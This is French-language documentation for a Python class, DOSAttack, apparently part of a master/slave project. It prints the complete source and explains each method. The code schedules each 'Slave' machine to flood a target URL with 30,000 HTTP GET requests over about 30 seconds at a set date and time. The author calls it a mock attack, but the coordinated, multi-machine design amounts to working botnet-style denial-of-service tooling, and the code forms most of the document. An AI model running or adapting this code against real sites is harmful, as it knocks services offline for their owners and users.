## DOSAttack

Cette classe permet d'envoyer des requêtes http à une url et une date précise à partir de chaque machine Slave qui en a reçu l'ordre. Une instance de DOSAttack est créée par cible (voir DOSManager)

##### Note: DOS = Denial of Service (pas DDOS)

Tout d'abord, voici le fichier DOSAttack.py dans son entièreté:

<details>

<summary>DOSAttack.py</summary>

```python
import threading
import time
from datetime import datetime

import requests

registered_attacks = list()


class DOSAttack(object):

    SECS = 1.0
    attacking = False

    def __init__(self, target, date):
        self.target = target
        self.date = date

    def check_current_time(self):
        while not self.attacking:
            c_time = str(datetime.now())[:-10]
            if c_time == self.date:
                threading.Thread(target=self.request_target).start()
                self.attacking = True
            time.sleep(self.SECS)

    def request_target(self):
        print("Attacking", self.target)

        i = 0
        # Will request the server for 30 secs
        while i < 30000:
            requests.get(self.target)
            time.sleep(0.001)
            i = i+1

        print("Attack on", self.target, "over")

    def initialize(self):
        threading.Thread(target=self.check_current_time).start()

```

</Details>

***

### Champs

* target, l'url de la cible des requêtes
* date, la date exprimée en année-mois-jour heure:minute (pas de seconde)
* attacking, booléen permettant de savoir si les requêtes sont en cours
* SECS, une constante valant 1.0, définissant l'intervalle de temps (en seconde) entre chaque vérification de la date

***

### Initialisation

```python
def __init__(self, target, date):
    self.target = target
    self.date = date
```

Lors de l'initialisation, la date et la cible sont donnés en paramètres, étant variable à chaque DOSAttack différentes

***

### Méthodes

* ### request_target(self)

request_target a la simple tâche de faire 30 000 requêtes http en 30 secondes, dans le but de faire un semblant d'attaque. time.sleep n'étant pas efficace pour des intervalles de temps si petit (milliseconde), cette implémentation n'est absolument pas idéale pour une utilisation "sérieuse"

```python
import requests
```

```python
requests.get(self.target)
```

<details>

<summary>request_target</summary>

```python
def request_target(self):
        print("Attacking", self.target)

        i = 0
        # Will request the server for 30 secs
        while i < 30000:
            requests.get(self.target)
            time.sleep(0.001)
            i = i+1

        print("Attack on", self.target, "over")

```

</Details>

Ceci est ce qui permet d'effectuer aisément des requêtes http au travers de la bibliothèque [requests](https://realpython.com/python-requests/)

* ### check_current_time(self)

Cette méthode, tant que 'attacking' est faux, compare toutes les secondes (défini par SECS) la date actuelle et la date du champ 'date'. Dès l'instant qu'elles sont similaires, la méthode 'request_target' est démarrée sur un nouveau thread et la valeur du champ 'attacking' passe à vrai. L'utilisation de time.sleep ne cause aucun problème au reste du programme étant donné que cette méthode (check_current_time) a été démarré sur un autre thread

```python
c_time = str(datetime.now())[:-10]
```

Cette ligne de code permet de récupérer la date actuelle, d'y retirer les secondes et fractions de seconde pour ensuite cast la date en string. Tout ceci est dans le but de comparer aisément les 2 dates ('date' et 'c_time')

<details>

<summary>check_current_time</summary>

```python
def check_current_time(self):
        while not self.attacking:
            c_time = str(datetime.now())[:-10]
            if c_time == self.date:
                threading.Thread(target=self.request_target).start()
                self.attacking = True
            time.sleep(self.SECS)

```

</Details>

* ### initialize(self)

Cette méthode a pour but de démarrer un nouveau thread pour 'check_current_time' et est censé être appelé immédiatement après avoir créé une instance de DOSAttack. Le choix de créer cette méthode est là purement par intuitivité lors de l'utilisation de DOSAttack

```python
def initialize(self):
        threading.Thread(target=self.check_current_time).start()
```